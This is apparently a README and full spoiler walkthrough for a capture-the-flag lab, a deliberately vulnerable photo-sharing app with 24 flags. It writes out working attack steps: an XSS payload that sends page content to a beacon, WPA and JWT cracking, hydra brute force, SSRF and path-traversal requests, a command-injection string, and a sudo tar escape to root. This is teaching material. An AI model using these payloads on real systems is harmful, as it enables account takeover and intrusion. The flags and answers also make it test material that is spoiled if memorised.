# Glimpse

A **Red Team** room: a photo-sharing app with **24 hidden flags** across one target account and the
server behind it. The flagship "find as many as you can" machine — recon and OSINT, four independent
ways into the victim's account, then the long tail: private messages, photos, a PIN-locked vault,
a housemate, a moderator, an admin, and finally root on the box.

- Category **Network** (a full engagement), `hiddenFlags: true`, `needsKali`, `needsRoot`.
- One main container (`glimpse`): the site on **8090** and **sshd on 22** (`nmap` sees a real
  machine). A `viewer` companion (`pwnlabs/page-reader`) is the staff browser.
- Victim: **Dana Marin** (`@dana_m`). Every flag is per-lab, read from the environment at start-up,
  never printed on a page. There are no hints; a flag names itself only when you capture it.

## How the room works

The site is Flask + SQLite (`app.py`, `data.py`), served as `http://<lab>:8090`. The same container
runs `sshd`: the web app runs as `glimpse`, while SSH lets you in as a scoped `www` account that can
read only the live-session store — root is a climb from there. One beacon endpoint and a headless
`viewer` browser stand in for a staff member reading reports (the stored-XSS path). The WiFi handshake,
EXIF, steghide payload, PDF metadata and the AES blob are all built per lab at start-up.

| Key | Weakness | Where the flag is |
|---|---|---|
| `exif_gps` | GPS + a note left in a public photo's EXIF | `UserComment` of a `@dana_m` post photo |
| `api_leak` | the profile API over-shares | `_private.note` of `/api/users/dana_m` |
| `doc_meta` | a posted PDF keeps its author metadata | `Author` of `media-kit.pdf` |
| `wpa_psk` | a WPA2 handshake from her "new router" post, cracked offline | the `/router` admin page (PSK) |
| `login_brute` | her password is an OSINT word | shown in her account once you are in |
| `login_wifi` | a housemate reuses the WiFi passphrase | shown in `@max_t`'s account |
| `login_xss` | a report runs in the staff browser | exfiltrated from `/staff/inbox` to `/beacon` |
| `login_ssh` | a weak SSH account reads the session store | `~www/NOTES.txt` over SSH |
| `dm_note` | a flag written plainly in a DM | Dana ↔ Leo conversation |
| `dm_encoded` | a base64 blob in a DM | same conversation |
| `dm_photo_gps` | EXIF on a photo sent in a DM | `UserComment` of `trip.jpg` |
| `steg_photo` | steghide inside a DM photo | `secret.jpg`, passphrase in a DM |
| `vault_pin` | the "My Eyes Only" 4-digit PIN | shown when the vault unlocks |
| `vault_secret` | the secret behind the PIN | the vault photo's caption and EXIF |
| `deleted_dm` | an "unsent" message still in the export | `/dm/<h>/history.json` |
| `aes_blob` | an AES-256-CBC blob with the key alongside | a DM |
| `friend_account` | a moderator's password leaked in a DM | shown in `@leo_k`'s account |
| `idor_reports` | reports load by id with no owner check | `/reports/1` |
| `jwt_admin` | `/admin` trusts the role in the JWT | the admin console |
| `admin_users` | the admin console lists everyone | `/admin/users` |
| `ssrf_internal` | the image preview fetches any URL | the server's own `/internal/metrics` |
| `lfi_config` | a download joins a path with no guard | `config.ini` below the web root |
| `cmdi_tool` | an admin tool pastes the host into a shell | the on-call note |
| `root` | a loose `sudo` rule | `/root/root.txt` |

## Walkthrough (spoilers)

Flags are the `pwnlabs{...}` strings; send each as you get it. `<lab>` is your lab's address.

### Recon — no account yet
- **exif_gps / doc_meta.** On `@dana_m`'s profile, download a post photo and `media-kit.pdf`.
  `exiftool post1.jpg` → `UserComment`; `exiftool media-kit.pdf` → `Author`.
- **api_leak.** `curl http://<lab>:8090/api/users/dana_m` returns a `_private` block the page hides.
- **wpa_psk.** `robots.txt` mentions `/router`. The "new router" post links `home.cap`. Crack it:
  `aircrack-ng -w /usr/share/wordlists/rockyou.txt home.cap` → the passphrase. Then open
  `http://<lab>:8090/router` with `admin` / that passphrase.

### Four ways in
- **login_brute.** Her posts show her dog **Biscuit** and the year **2021**. Build a wordlist
  (`cewl`, plus mangling) and `hydra` the login; the password is `biscuit2021`. You are in `@dana_m`.
- **login_wifi.** The router page says her flatmate **Max** reuses the WiFi passphrase. Log in as
  `@max_t` with the cracked PSK.
- **login_xss.** Report a problem (`/contact`) whose body is
  `<script>fetch('/beacon?d='+encodeURIComponent(document.documentElement.innerHTML))</script>`.
  The staff browser opens the queue; read it back at `/beacon`.
- **login_ssh.** `ssh www@<lab>` (password `glimpse2023`, found as a leaked maintenance credential).
  `cat ~/NOTES.txt`. The live sessions under `/tmp/glimpse/sessions` let you ride Dana's cookie too.

### Inside the account (as Dana)
- **dm_note / dm_encoded / aes_blob.** Read the conversation with `@leo_k`. One line is a flag; one is
  base64; one is an AES-256-CBC blob with its key and IV written beside it
  (`echo <b64> | openssl enc -d -aes-256-cbc -K <key> -iv <iv> -a`).
- **dm_photo_gps / steg_photo.** A photo in the thread has GPS in EXIF. Another, `secret.jpg`, hides a
  flag with steghide — the DM says the passphrase is Biscuit's name lowercase:
  `steghide extract -sf secret.jpg -p biscuit`.
- **vault_pin / vault_secret.** `/vault` wants a 4-digit PIN and never locks you out, so brute all
  10000. It unlocks to a flag and a secret photo (also in the photo's EXIF).
- **deleted_dm.** The thread export `GET /dm/leo_k/history.json` still returns a message she unsent.

### Escalate → housemate → moderator → admin → server
- **friend_account.** A DM hands you Leo's password. Log in as `@leo_k` (a moderator).
- **idor_reports.** `GET /reports/1` — any logged-in user can read any report by number.
- **jwt_admin / admin_users.** The session is a JWT signed `HS256`. The secret is a rockyou word
  (crack your own token with `hashcat -m 16500`, or read it via `lfi_config`). Forge
  `{"sub":"you","role":"admin"}` → `/admin`, then `/admin/users`.
- **ssrf_internal.** `GET /preview?url=http://127.0.0.1:8090/internal/metrics` — the server reaches its
  own loopback, which the gateway cannot.
- **lfi_config.** `GET /files/../config.ini` reads the app config (the JWT secret and a flag).
- **cmdi_tool.** The admin diagnostics tool runs the host in a shell:
  `/admin/diag?host=x;cat%20/tmp/glimpse/oncall.txt`.
- **root.** As `www`, `sudo -l` shows `tar`. GTFOBins:
  `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`, then read
  `/root/root.txt`.

## What to remember

A real account is not taken by one magic bug. You get in the easy way someone left open (a reused
WiFi key, an OSINT password, a careless staff browser), and from that small foothold you walk
through everything it touches. Each step is a common mistake; together they are the whole house.

## Build & verify

```powershell
python tools/build.py glimpse
```

There is no `solve.py` (like the other machines, it is verified by hand from a real Kali): the SSH,
steghide and WPA steps need tools the solver image does not carry.
